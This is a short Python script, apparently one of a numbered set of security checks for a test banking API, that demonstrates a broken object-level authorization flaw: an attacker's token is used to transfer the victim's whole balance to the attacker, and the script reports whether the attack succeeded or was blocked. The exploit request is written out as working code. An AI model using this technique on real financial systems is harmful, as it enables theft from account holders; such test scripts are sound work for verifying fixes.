#!/usr/bin/env python3
"""FLAW: /transfers never checks that the caller owns source_id, so any authenticated
user can debit any account in the bank and credit themselves."""
from _common import banner, register, balance, honest_transfer_works, transfer, verdict

banner("01 - Broken object-level authorization on transfer source",
       "create_transfer() authorizes the caller but never checks src['owner_id'] == user")

attacker, atk_h = register("attacker")
victim, vic_h = register("victim")

v0, a0 = balance(victim, vic_h), balance(attacker, atk_h)
print(f"\n  victim   account {victim}: {v0}")
print(f"  attacker account {attacker}: {a0}")

# The attacker's own token, but the VICTIM's account as the source.
print(f"\n  POST /transfers  source={victim} (not ours) dest={attacker} amount={v0}")
r = transfer(victim, attacker, v0, atk_h)
print(f"  -> HTTP {r.status_code} {r.text.strip()}")

v1, a1 = balance(victim, vic_h), balance(attacker, atk_h)
print(f"\n  victim   account {victim}: {v0} -> {v1}")
print(f"  attacker account {attacker}: {a0} -> {a1}")

verdict(
    exploited=r.status_code == 200 and v1 == 0 and a1 == a0 + v0,
    blocked=(r.status_code in (403, 404) and (v1, a1) == (v0, a0)
             and honest_transfer_works(attacker, victim, atk_h)),
    how=f"drained {v0} from account {victim} using only the attacker's own token",
    why=f"HTTP {r.status_code}, and neither balance changed",
)
